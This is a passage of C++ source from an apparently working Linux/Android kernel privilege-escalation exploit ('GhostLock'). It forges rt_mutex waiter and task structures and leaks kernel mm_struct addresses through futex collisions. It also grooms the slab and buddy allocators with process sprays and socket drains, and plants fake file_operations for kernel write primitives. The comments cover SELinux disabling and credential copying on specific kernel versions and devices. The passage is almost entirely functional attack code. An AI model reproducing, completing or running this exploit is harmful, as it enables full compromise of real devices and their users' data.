                        memory::waiter_tree_stamp(write_layout);
                put64(p, kernel::W0_OFF + 0x18, pi_stamp.pc);    /* pi pc    = value / parent */
                put64(p, kernel::W0_OFF + 0x20, pi_stamp.right); /* pi right                  */
                put64(p, kernel::W0_OFF + 0x28, pi_stamp.left);  /* pi left                   */
                put64(p, kernel::W0_OFF + 0x30, waiter_task); /* task */
                put64(p, kernel::W0_OFF + 0x38, (session::g_exploit_session.heap.current.fake_lock)); /* lock */
                /* waiter+0x40 is `int prio` on 5.10 -- there is no wake_state field
                 * (the 6.6 shape puts wake_state at 0x40 and prio at 0x44). Writing
                 * the 6.6 pair here left prio = 0, so `rt_mutex_top_waiter()`
                 * returned this page waiter (prio 0 = highest) instead of the
                 * requeued stack waiter, and the "prio > 120 gates this erase" arm
                 * never ran.
                 *
                 * 5.15/6.1 do have wake_state, at the same +0x40, with prio at
                 * +0x44 -- so the pair is family-shaped, not constant. compact
                 * covers both; the profile's release decides (see
                 * Profile::compact_waiter_has_wake_state). */
                /* The carrier insert needs this page waiter to stay the lock's
                 * leftmost waiter.  rt_mutex_enqueue() marks the new waiter
                 * leftmost only when it is `less` than the cached first; with
                 * this page waiter PRIO 0 (kernel-highest) the requeued stack
                 * waiter is never less, so `waiters.rb_leftmost` stays here.
                 * That matters after [7]: rt_mutex_dequeue()'s
                 * rb_erase_cached() sets `rb_leftmost = rb_next(erased)`, and
                 * for the stamped stack node rb_next() is the stored value
                 * (&C.list).  [11] would then call rt_mutex_enqueue_pi() with
                 * our page as a waiter and hang the walk (measured 2026-12-01:
                 * the box resets ~21 s after the stamped erase).  With this
                 * waiter leftmost, [11] finds `waiter != top` and
                 * `prerequeue_top == fake_w0 != waiter` and does nothing.
                 * Every other route keeps FAKE_WAITER_PRIO. */
                /* Lab lever (2026-12-02, QEMU): keep the page waiter at the
                 * normal fake prio so the requeued stack waiter can become the
                 * lock's top and the pi erase is reached. Diagnostic only. */
                const bool page_prio_normal = [] {
                    const char *v = getenv("GHOSTLOCK_LAB_PAGE_PRIO_NORMAL");
                    return v != nullptr && v[0] == '1';
                }();
                const int32_t page_prio =
                        (g_carrier_page.active && !page_prio_normal)
                                ? 0
                                : kernel::FAKE_WAITER_PRIO;
                if (wake_state_layout) {
                    put32(p, kernel::W0_OFF + 0x40, 0); /* wake_state */
                    put32(p, kernel::W0_OFF + 0x44,
                          static_cast<uint32_t>(page_prio)); /* prio */
                } else {
                    put32(p, kernel::W0_OFF + 0x40,
                          static_cast<uint32_t>(page_prio)); /* prio */
                    put32(p, kernel::W0_OFF + 0x44, 0); /* 5.10 padding before deadline */
                }
                put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                put64(p, kernel::W0_OFF + 0x50, 0); /* ww_ctx */
            } else {
                /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
                put64(p, kernel::W0_OFF + 0x00, 1);
                put64(p, kernel::W0_OFF + 0x08, 0);
                put64(p, kernel::W0_OFF + 0x10, 0);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TASK_OFF, waiter_task);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_LOCK_OFF,
                      (session::g_exploit_session.heap.current.fake_lock));
                put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_WAKE_STATE_OFF, 0);
                put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_WW_CTX_OFF, 0);
            }

            /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
            uint32_t ft_prio_off = compact
                                       ? v->task.prio
                                       : ghostlock::profile::fake_task_prio_off();
            uint32_t ft_nprio_off = compact
                                        ? v->task.normal_prio
                                        : ghostlock::profile::fake_task_normal_prio_off();
            uint32_t ft_tg_off = compact
                                     ? v->task.sched_task_group
                                     : ghostlock::profile::fake_task_task_group_off();
            uint32_t ft_pi_lock_off = compact
                                          ? v->task.pi_lock
                                          : ghostlock::profile::fake_task_pi_lock_off();
            uint32_t ft_pi_wait_off = compact
                                          ? v->task.pi_waiters
                                          : ghostlock::profile::fake_task_pi_waiters_off();
            uint32_t ft_pi_top_off = compact
                                         ? v->task.pi_top_task
                                         : ghostlock::profile::fake_task_pi_top_task_off();
            uint32_t ft_pi_blocked_off = compact
                                             ? v->task.pi_blocked_on
                                             : ghostlock::profile::fake_task_pi_blocked_on_off();

            put32(p, fake_task_off + kernel::FAKE_TASK_USAGE_OFF, 0x100);
            put32(p, fake_task_off + ft_prio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_nprio_off, kernel::FAKE_TASK_PRIO);
            put32(p, fake_task_off + ft_pi_lock_off, 0);
            /* pi_waiters stays EMPTY (root and leftmost both NULL).
             *
             * Pointing them at the page waiter's pi node (build I, 19:2x) hung the
             * walk: rt_mutex_dequeue_pi() erases that node but does NOT repoint the
             * root — its __rb_change_child(parent = pc = value) stores into our page,
             * not into root — so the very next rt_mutex_enqueue_pi() at [11]
             * descends from the stale root straight into the node it just erased.
             * The walker's prio (task->prio, ~120, written over ours at rtmutex.c:681)
             * is less than FAKE_WAITER_PRIO (140), so the descent takes rb_left =
             * target, and `*(target)` is the value the erase just wrote (our page
             * address) whose own rb_right holds the collateral `target` — the chase
             * walks out of our page into kernel .data and never returns.
             *
             * Empty, the enqueue links the stack waiter as the new root with no
             * descent at all, and task_has_pi_waiters() is false in the next
             * iteration, which ends the walk. */
            put64(p, fake_task_off + ft_pi_wait_off, 0);
            put64(p, fake_task_off + ft_pi_wait_off + 0x08, 0);
            put64(p, fake_task_off + ft_tg_off, task_group);
            put64(p, fake_task_off + ft_pi_top_off, pi_top_task);
            put64(p, fake_task_off + ft_pi_blocked_off, 0);

            put64(p, kernel::RIGHT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::RIGHT_OFF + 0x08, 0);
            put64(p, kernel::RIGHT_OFF + 0x10, 0);

            put64(p, kernel::LEFT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            put64(p, kernel::LEFT_OFF + 0x08, 0);
            put64(p, kernel::LEFT_OFF + 0x10, 0);

            if (write_layout.needs_credential_copy &&
                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {
                return 0;
            }

            /* The KDP stage's carrier page: controller C and data D (the
             * miscdevice/simple_attr overlay), the fake file_operations and
             * the read format. The buffer's page base sits at `p - delta`;
             * the objects are at page 0x7000, clear of the route's fake
             * lock/waiter/task in both payload layouts. The surrounding
             * buffer fill is 0x41, so the carrier region is zeroed first
             * (the simple_attr mutex must be the zeroed fast-path shape). */
            if (g_carrier_page.active) {
                const CarrierPagePlan &plan = g_carrier_page;
                unsigned char *q = p - static_cast<std::ptrdiff_t>(payload_delta);
                unsigned char *carrier = q + kCarrierPageOff;
                memset(carrier, 0, 0x160);
                memcpy(carrier, "%llx\n", 6);
                put64(carrier, kCarrierFopsOff - kCarrierPageOff + plan.fops_owner, 0);
                put64(carrier, kCarrierFopsOff - kCarrierPageOff + plan.fops_llseek,
                      plan.llseek);
                put64(carrier, kCarrierFopsOff - kCarrierPageOff + plan.fops_read,
                      plan.read);
                put64(carrier, kCarrierFopsOff - kCarrierPageOff + plan.fops_write,
                      plan.write);
                const uintptr_t c = base + kCarrierCOff;
                const uintptr_t d = base + kCarrierDOff;
                const uintptr_t fops = base + kCarrierFopsOff;
                const uintptr_t fmt = base + kCarrierPageOff;
                unsigned char *cp = carrier + (kCarrierCOff - kCarrierPageOff);
                unsigned char *dp = carrier + (kCarrierDOff - kCarrierPageOff);
                put32(cp, plan.miscdevice_minor, plan.minor);
                put64(cp, plan.miscdevice_fops, fops);
                put64(cp, plan.simple_attr_set, plan.set);
                put64(cp, plan.miscdevice_list, d + plan.miscdevice_list);
                /* DIAGNOSTIC (control 4): GhostSam's seed red line -- next
                 * stays the second node, prev is 0. */
                put64(cp, plan.miscdevice_list + 8, 0);
                /* C.data points at the write target (misc_list.next), not at
                 * C.minor. The stage's first write through fd_c is then a
                 * plain debugfs_u64_set that promotes the second node to the
                 * list head before it is opened, so the carrier never depends
                 * on the insert's walk leaving C.list.next intact (6.6 relinks
                 * the inserted value and destroys that link; 5.10 does not).
                 * A family-independent protocol: it uses only simple_attr_write
                 * and the profile's debugfs_u64_set, no PI walk. */
                put64(cp, plan.simple_attr_data, write_layout.left);
                put64(cp, plan.simple_attr_fmt, fmt);
                put32(dp, plan.miscdevice_minor, plan.second_minor);
                put64(dp, plan.miscdevice_fops, fops);
                put64(dp, plan.simple_attr_set, plan.set);
                put64(dp, plan.miscdevice_list, plan.uinput_list);
                put64(dp, plan.miscdevice_list + 8, 0); /* control 4 */
                put64(dp, plan.simple_attr_data, c + plan.simple_attr_data);
                put64(dp, plan.simple_attr_fmt, fmt);
                /* The delivery probe's sentinel: the stage reads it back
                 * through a proc_dointvec entry pointed at this page offset
                 * (docs/analysis/kdp-delivery-oracle-plan.md §3.3). The
                 * value write's collateral lands at probe_off + 8, outside the
                 * four sentinel bytes. */
                if (plan.probe_off != 0 &&
                    plan.probe_off + sizeof(uint32_t) <= kernel::KS_PAGE_SIZE) {
                    memcpy(q + plan.probe_off, &plan.probe_sentinel,
                           sizeof(plan.probe_sentinel));
                }
            }
        }
        return 1;
    }

    /* TODO(CPP07-OWNER): partial prepare failure injection still needs a
     * syscall-level fault-injection framework; the ownership refactor itself is
     * complete (CPP12h). Completion: add the framework, cover the early-exit
     * paths, then delete this comment and the residual row. */
    uintptr_t prepare_kernel_page(const memory::WriteRequest *request, bool leak_only) {
        struct timespec t_spray;
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        /* Release every userspace reference from the preceding write before the
         * context arrays are replaced. Keeping the final post-spray memfd pinned
         * leaked one mm_struct per stage and progressively poisoned later sprays. */
        close_reclaim_sockets();
        cleanup_page_prepare_state();
        /* The profile's measured stride sizes the spray. A value outside the
         * sane range is treated as absent and the compiled default applies;
         * the leak itself stays stride-agnostic. */
        uint32_t spray_stride = kernel::MM_STRUCT_SZ;
        const profile::kernel_offsets *stride_values = profile_values();
        if (stride_values && stride_values->misc.mm_struct_sz) {
            const uint32_t candidate = *stride_values->misc.mm_struct_sz;
            if (candidate >= 64 && candidate <= kernel::ORDER3_SIZE) {
                spray_stride = candidate;
            }
        }
        /* The order is a runtime fact: SLUB's calculate_order() sizes the cache
         * from nr_cpu_ids, so the rule is only a prior. The leak in this call
         * votes on the order for the next one; the spray contexts below are
         * sized from this call's choice. */
        const long configured_cpus = sysconf(_SC_NPROCESSORS_CONF);
        const uint32_t nr_cpu_ids =
                configured_cpus > 0 ? static_cast<uint32_t>(configured_cpus) : 1U;
        const uint32_t prior_order =
                kernelsnitch::slab_order_prior(spray_stride, nr_cpu_ids);
        const uint32_t slab_order = g_slab_order_vote.choose(prior_order);
        const size_t slab_size = kernelsnitch::slab_bytes(slab_order);
        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        /* The non-tcp payload stays inside one 8 KiB slab (the fake task's
         * pi fields end before 0x1b80); the tcp layout puts fake_task at
         * 0x5800, so it needs the compiled order-3 geometry. */
        const uint32_t required_order = tcp_layout ? kernel::MM_ORDER : 1U;
        if (slab_order < required_order) {
            pr_error("[spray] slab order %u (stride %u, %u cpus) is below the %s "
                     "payload's order %u; refusing\n",
                     slab_order, spray_stride, nr_cpu_ids,
                     tcp_layout ? "tcp" : "page", required_order);
            return 0;
        }
        /* One skb, one frag per message: send exactly the linear header plus
         * the slab-sized frag. A 2*slab_size send is split by AF_UNIX into a
         * first skb (linear 0xE80 + frag) and a second skb whose frag is the
         * page shifted by 0x180, so a delivery on that trailing frag carries
         * the wrong layout ([9] reads owner 0). Every message is therefore
         * one frag with the correct chunk-0 payload, and one send = one
         * order-3 block for the drain's accounting. */
        const size_t send_size =
                static_cast<size_t>(-kernel::SKB_DATA_DELTA) + slab_size;
        const size_t objects_per_slab = slab_size / spray_stride;
        mm_objs_per_slab = objects_per_slab != 0 ? objects_per_slab : 1;
        session::g_exploit_session.heap.mm_slab_size = slab_size;
        pr_info("[spray] mm_struct stride=%u objects_per_slab=%zu slab_order=%u "
                "slab_size=%zu send_size=%zu prior_order=%u leak_votes=%u\n",
                spray_stride, mm_objs_per_slab, slab_order, slab_size, send_size,
                prior_order, g_slab_order_vote.observations());
        size_t spray_partials = kernel::MM_PARTIALS;
        if (const char *v = getenv("GHOSTLOCK_LAB_MM_PARTIALS")) {
            const int requested = atoi(v);
            if (requested >= 0 && requested <= 64) {
                spray_partials = static_cast<size_t>(requested);
            }
        }
        /* ---- Page delivery: who actually needs it, and why the counts matter -------------
         *
         * A page-based ROUTE write is not uniformly page-dependent:
         *
         *  - W1's store is the [7] rt_mutex_dequeue erase on the STACK waiter's stamped
         *    tree entry. It never reads the page's owner/leftmost/pi node; the page only
         *    supplies a known, writable lock address (and must not have a foreign
         *    `leftmost` that trips the [6] BUG_ON). That is why the page-based W1 could
         *    report success on a page that was never reclaimed, and why its SELinux
         *    verify is a WRITE oracle, not a delivery oracle. With an anchor (a zeroed
         *    .bss lock) W1 needs no page at all; without one, this spray is still
         *    required -- but only to obtain the leaked mm address the route needs as its
         *    lock/value source, not to deliver the payload. The [7] store and the
         *    collateral writes (value & ~3, value + 8) land in the direct map regardless
         *    of who owns the page.
         *
         *  - The UMH carrier insert is the ONLY consumer of the page's CONTENT: its
         *    parking shape stores through [11] rt_mutex_dequeue_pi(fake_task, page_waiter),
         *    which reads our owner = fake_task|1 and erases our pi-node stamp. That
         *    requires the sprayed payload to be delivered to `base`.
         *
         * Delivery requires the freed mm_struct slab to be DISCARDED by SLUB to the
         * buddy (the skb/pipe allocates pages from the buddy, never from a cache's
         * partial list). mm_struct has no shrinker and its empty slabs are retained;
         * measured on 5.10.236 (2026-12-02): the reference driver's scale here (32
         * prepare slabs live + 6 slabs killed) discards NOTHING, while a controlled
         * dominance test that forked and killed 2000 children on one CPU produced 47
         * mm-slab discards. The prepare pool below exists to consume the cache's
         * scattered free slots so the spray's killed objects sit in fresh, exclusively
         * spray-owned slabs that can actually be emptied; the port had cut it to 8
         * slabs when W1 went page-free, and the page path was never re-validated.
         * Retuning this layer (pool size, killed-spray scale, and making the leak target
         * a slab that was discarded) is the prerequisite for any carrier insert. */
        prepare_ctxs(spray_partials);

        session::g_exploit_session.heap.skb_buffer =
                std::make_unique<unsigned char[]>(send_size);
        memset(skb_buf(), 0x41, send_size);

        /* Lab lever (2026-12-02): the clone syscalls allocate the children's
         * mm_structs on whatever CPU the parent is running on. Unpinned, the
         * pre/post groomer scatters across CPUs and the leaked child's slab is
         * often shared with foreign mms -- the leak close then only freezes a
         * partial slab, and it can never be emptied/discarded. Pinning the
         * allocation phase to the route's main CPU makes the pre(33)+leak+
         * post(34) sequence share one slab. */
        if (const char *v = getenv("GHOSTLOCK_LAB_PIN_ALLOC")) {
            if (v[0] == '1') {
                (void) kernel::pin_to_core(
                        static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
                pr_info("[spray] allocation phase pinned to cpu=%zu\n",
                        static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
            }
        }

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            prepare_ctx.childs[i] = clone_child();
            prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
        }

        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            spray_ctx.childs[i] = clone_child();
            spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
        }

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        /* The leak scans a stride-agnostic grid (32 primary, 8 last resort;
         * 4 KiB outer). The measured stride sizes the spray only, so an
         * imprecise value shapes the heap slightly differently but cannot
         * hide the mm from the leak. In the generation probe (leak_only) the
         * stride is what is being measured, so no stride is known: the
         * placeholder default must not feed the scan-side geometry filter
         * (object_stride 0 disables it) or the real mm object is rejected and
         * the sweep never ends. */
        const size_t scan_object_stride =
                leak_only ? 0 : static_cast<size_t>(spray_stride);
        kernelsnitch::KernelSnitchOwner snitch = kernelsnitch::KernelSnitchOwner::create(
            kernelsnitch::SCAN_PRIMARY_INNER, 0, static_cast<size_t>(cpu_count),
            ghostlock::profile::kernelsnitch_collisions(), scan_object_stride, 0,
            static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        /* The forked leak child borrows the shared mmap context through this
         * compatibility alias; the owner remains the only releaser. */
        auto clear_snitch_alias =
                make_scope_exit([]() noexcept { ks = nullptr; });
        ks = snitch.get();
        pr_info("[spray] mm spray + kernelsnitch ready (cpu=%d) +%lldms\n",
                cpu_count, ms_since(&t_spray));

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.childs[i] = clone_child();
        }
        child_leak = ChildProcess(clone_leak_child());
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.childs[i] = clone_child();
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
        }
        session::g_exploit_session.heap.leak_memfd.reset(open_memfd(child_leak.get()));
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            kill_child(pre_ctx.childs[i]);
        }
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            kill_child(post_ctx.childs[i]);
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            kill_child(spray_ctx.childs[i]);
        }
        /* Keep the prepare pool's mm_structs (each /proc/<pid>/mem fd holds
         * mmgrab) but reap the 200 helper tasks now. Leaving them alive made
         * the app exceed Android's 32-phantom-process limit; the periodic
         * trimmer then SIGKILLed the native mid-run on OnePlus 6.6 (the
         * spray/pre/post tasks are already killed above for the same reason).
         * kill_child(0) is a no-op, so the cleanup loops stay safe. */
        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            kill_child(prepare_ctx.childs[i]);
            prepare_ctx.childs[i] = 0;
        }
        pr_info("[spray] finding futex collisions... +%lldms\n",
                ms_since(&t_spray));
        {
            struct timespec t_wait;
            clock_gettime(CLOCK_MONOTONIC, &t_wait);
            const pid_t leak_pid = child_leak.get();
            int32_t leak_status = 0;
            pid_t wp = 0;
            long long last_beat = 0;
            for (;;) {
                wp = waitpid(leak_pid, &leak_status, WNOHANG);
                if (wp == leak_pid) {
                    child_leak.mark_reaped();
                    break;
                }
                if (wp < 0) {
                    pr_warning("waitpid leak child: %m\n");
                    child_leak.mark_reaped();
                    break;
                }
                long long waited = ms_since(&t_wait);
                uint32_t timeout_ms =
                        session::g_exploit_session.profile.execution()
                        ->heap_kernelsnitch_timeout_ms;
                if (static_cast<uint64_t>(waited) >= timeout_ms) {
                    pr_warning("leak child stuck >%ums, killing it\n", timeout_ms);
                    (void) child_leak.terminate_and_wait(SIGKILL);
                    break;
                }
                if (waited - last_beat >= 2000) {
                    size_t scan_done = ks->scan_done;
                    size_t scan_total = ks->total_futexes;
                    if (scan_done > scan_total) scan_done = scan_total;
                    size_t scan_id = (scan_done * 4096) | ((scan_done * 8) % 4096);
                    if (scan_id > static_cast<size_t>FUTEX_SZ) scan_id = static_cast<size_t>FUTEX_SZ;
                    pr_info("[spray]   still finding collisions (%llds) %zu%% "
                            "(futex 0x%zx/0x%zx)...\n",
                            waited / 1000,
                            scan_total ? scan_done * 100 / scan_total : 0,
                            scan_id, (size_t) FUTEX_SZ);
                    last_beat = waited;
                }
                usleep(50000);
            }
            if (wp == leak_pid &&
                (!WIFEXITED(leak_status) || WEXITSTATUS(leak_status) != 0)) {
                pr_warning("leak child exit status=%d\n", leak_status);
            }
        }
        if (!snitch.has_collisions()) {
            pr_warning("[spray] futex collisions not found\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        pr_info("[spray] futex collisions found +%lldms\n",
                ms_since(&t_spray));
        (void) snitch.scan();
        pr_info("[spray] mm_struct leaked=0x%zx +%lldms\n",
                snitch.result(), ms_since(&t_spray));
        uintptr_t leaked = snitch.result();
        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
        leaked |= static_cast<uintptr_t>(0xf) << 56;
        (session::g_exploit_session.heap.current.last_mm_struct) = leaked;
        /* mm_structs live in the direct map */
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < kernel::KERNELSNITCH_IDENTITY_START ||
            leaked >= kernel::g_direct_map_end) {
            pr_warning("KernelSnitch mm_struct leak failed\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        /* Fail closed on a structurally impossible leak: the slab-order vote
         * only reorders on a failed candidate. An address that cannot be an
         * mm object under any supported slab order must never become the
         * insert target; a retryable prepare failure is the safe outcome.
         * The generation probe (leak_only) has no measured stride yet, so it
         * cannot apply this gate against the placeholder default. */
        if (!leak_only &&
            !kernelsnitch::slab_candidate_plausible(leaked, spray_stride)) {
            pr_warning("[spray] leaked address fails the slab geometry; refusing "
                       "the run\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        /* The fresh leak votes on the order: a candidate that failed once is
         * out, and a prior that has never failed is kept. A corrected order
         * applies to the next prepare call (the contexts are already sized). */
        g_slab_order_vote.observe(leaked, spray_stride);
        pr_info("[spray] slab vote prior=%u chosen=%u next=%u leaks=%u\n",
                prior_order, slab_order, g_slab_order_vote.choose(prior_order),
                g_slab_order_vote.observations());

        uintptr_t base = leaked & ~(slab_size - 1);
        if (leak_only) {
            /* Probe round: the mm_struct leak is the whole result. Tear the
             * spray down exactly as the payload path does at its tail, minus
             * the page write and the reclaim sockets, then hand the base back;
             * the caller reads the offset from last_mm_struct. */
            pr_info("[stride] mm_struct leaked=0x%zx +%lldms\n",
                    leaked, ms_since(&t_spray));
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                SYSCHK(close(prepare_ctx.memfds[i]));
                prepare_ctx.memfds[i] = -1;
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return base;
        }
        if (!prepare_skb_payload(base, slab_size, send_size, request)) {
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        LabPageWatch lab_watch;
        bool lab_watch_on = false;
        const char *lab_watch_env = getenv("GHOSTLOCK_LAB_PAGE_WATCH");
        if (lab_watch_env && lab_watch_env[0] == '1') {
            lab_watch_on = lab_watch.arm(base + 0x300, 8);
            pr_info("[lab] page watch %s base=0x%zx\n",
                    lab_watch_on ? "armed" : "failed", static_cast<size_t>(base));
        }

        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
        session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
        /* Lab lever (2026-12-02): each sendmsg(64 KiB) allocates one order-3
         * frag, so the send budget caps how many freed order-3 blocks the
         * vehicle can walk. The default 1 MiB sndbuf allows ~15 sends; raising
         * it lets a run test whether the leaked block is reached at all. */
        int32_t sndbuf = 1 << 20;
        if (const char *v = getenv("GHOSTLOCK_LAB_SNDBUF")) {
            const int requested = atoi(v);
            if (requested >= (1 << 20) && requested <= (8 << 20)) {
                sndbuf = requested;
            }
        }
        setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        int32_t reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
        if (reclaim_flags >= 0) {
            fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
        }
        std::array<int32_t, 2> pcp_shaping_sv{};
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));

        struct iovec iov{};
        iov.iov_base = skb_buf();
        iov.iov_len = send_size;

        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        /* Lab lever (2026-12-03): drain the order-3 free lists of the slab's
         * migratetype immediately before the leak close.  Measured in the QEMU
         * guest with this geometry (960 B/34 objs/order 3): when the leak slab
         * is discarded, its physical order-3 buddy is usually a FREE order-3
         * block, so __free_one_page merges the pair and the leak block becomes
         * either the head of an order-4 free block (target page private=4,
         * PageBuddy set) or, when the order-5 neighbour is free too, is added
         * to the order-4 TAIL.  Order-3 frag allocations only walk the order-3
         * list, so in both cases the reclaim sends never reach the leak block
         * (QEMU: 1418-entry unmovable order-3 list; diting: ~700).  Allocating
         * K 64 KiB AF_UNIX messages (one order-3 frag each) pins the buddy and
         * empties the order-3 list; the leak close then lands on a near-empty
         * list and the very next frag allocation takes it -- measured 5/5 in
         * QEMU at K>=1400 (guest list size), with the payload bytes visible at
         * the leaked slab address.  GHOSTLOCK_LAB_DRAIN_SENDS selects K; the
         * sockets are deliberately left open so the frag pages stay allocated
         * through the route. */
        /* Total free blocks at order 3 across zones, from /proc/buddyinfo.
         * The file is 0444; SELinux gates it while enforcing and W1 makes
         * SELinux permissive, so the stage can read it. -1 when unreadable. */
        auto order3_total_free = []() -> long long {
            int fd = open("/proc/buddyinfo", O_RDONLY | O_CLOEXEC);
            if (fd < 0) return -1;
            char b[2048];
            const ssize_t n = read(fd, b, sizeof(b) - 1);
            close(fd);
            if (n <= 0) return -1;
            b[n] = 0;
            long long total = 0;
            char *line = b;
            while (line != nullptr && *line != 0) {
                char *nl = strchr(line, '\n');
                if (nl != nullptr) *nl = 0;
                char *zone = strstr(line, "zone");
                if (zone != nullptr) {
                    char *p = zone;
                    /* skip "zone", the zone name, then read orders 0..10 */
                    while (*p != 0 && *p != ' ') p++;
                    while (*p == ' ') p++;
                    while (*p != 0 && *p != ' ') p++;
                    long long vals[11];
                    int got = 0;
                    while (got < 11 && *p != 0) {
                        while (*p == ' ') p++;
                        if (*p < '0' || *p > '9') break;
                        vals[got++] = strtoll(p, &p, 10);
                    }
                    if (got == 11) total += vals[3];
                }
                line = nl != nullptr ? nl + 1 : nullptr;
            }
            return total;
        };
        /* One batch of drain messages, spread over as many sockets as the
         * per-socket wmem budget needs (~200). The sockets stay open: the frags
         * must stay allocated until after the payload send. */
        auto drain_send_batch = [&](int32_t n) -> int32_t {
            constexpr int32_t kMsgsPerSocket = 200;
            int32_t sent = 0;
            while (sent < n) {
                std::array<int32_t, 2> drain_sv{-1, -1};
                if (socketpair(AF_UNIX, SOCK_STREAM, 0, drain_sv.data()) != 0) break;
                int32_t drain_sndbuf = 8 << 20;
                setsockopt(drain_sv[0], SOL_SOCKET, SO_SNDBUF, &drain_sndbuf,
                           sizeof(drain_sndbuf));
                int32_t drain_flags = fcntl(drain_sv[0], F_GETFL, 0);
                if (drain_flags >= 0) {
                    fcntl(drain_sv[0], F_SETFL, drain_flags | O_NONBLOCK);
                }
                const int32_t cap = std::min(kMsgsPerSocket, n - sent);
                int32_t got = 0;
                for (int32_t i = 0; i < cap; i++) {
                    errno = 0;
                    if (sendmsg(drain_sv[0], &msg, MSG_DONTWAIT) <= 0) break;
                    got++;
                }
                sent += got;
                if (got == 0) break;
                /* fds stay open on purpose (see above) */
            }
            return sent;
        };
        /* Delivery drain (plan §5.2.2). The freed mm slab coalesces with its
         * physical order-3 buddy unless that buddy is allocated, and the
         * order-3 free lists are deep enough that the payload send never walks
         * to a merged block. Draining order-3 blocks right before the leak
         * close pins the buddy and leaves the close's block among the first
         * frags. The requirement is the *unmovable* order-3 depth, which is
         * per-boot state -- no static count is safe. unmovable <= total, and
         * the total is readable from /proc/buddyinfo after W1, so the product
         * path drains until the total is <= the margin (or stops falling), under
         * a hard cap. GHOSTLOCK_LAB_DRAIN_SENDS forces an exact count for
         * measurements; an unreadable counter falls back to a fixed overshoot
         * (probabilistic, §5.2.2). */
        auto drain_order3_lists = [&]() {
            if (const char *fixed_env = getenv("GHOSTLOCK_LAB_DRAIN_SENDS")) {
                int32_t fixed = atoi(fixed_env);
                if (fixed > 0) {
                    if (fixed > 8192) fixed = 8192;
                    const int32_t sent = drain_send_batch(fixed);
                    pr_info("[drain] fixed sent=%d want=%d free3=%lld\n", sent,
                            fixed, order3_total_free());
                    return;
                }
            }
            int32_t margin = 8;
            if (const char *v = getenv("GHOSTLOCK_LAB_DRAIN_MARGIN")) {
                const int n = atoi(v);
                if (n >= 0 && n <= 64) margin = n;
            }
            int32_t cap = 4096;
            if (const char *v = getenv("GHOSTLOCK_LAB_DRAIN_CAP")) {
                const int n = atoi(v);
                if (n >= 128 && n <= 8192) cap = n;
            }
            constexpr int32_t kBatch = 256;
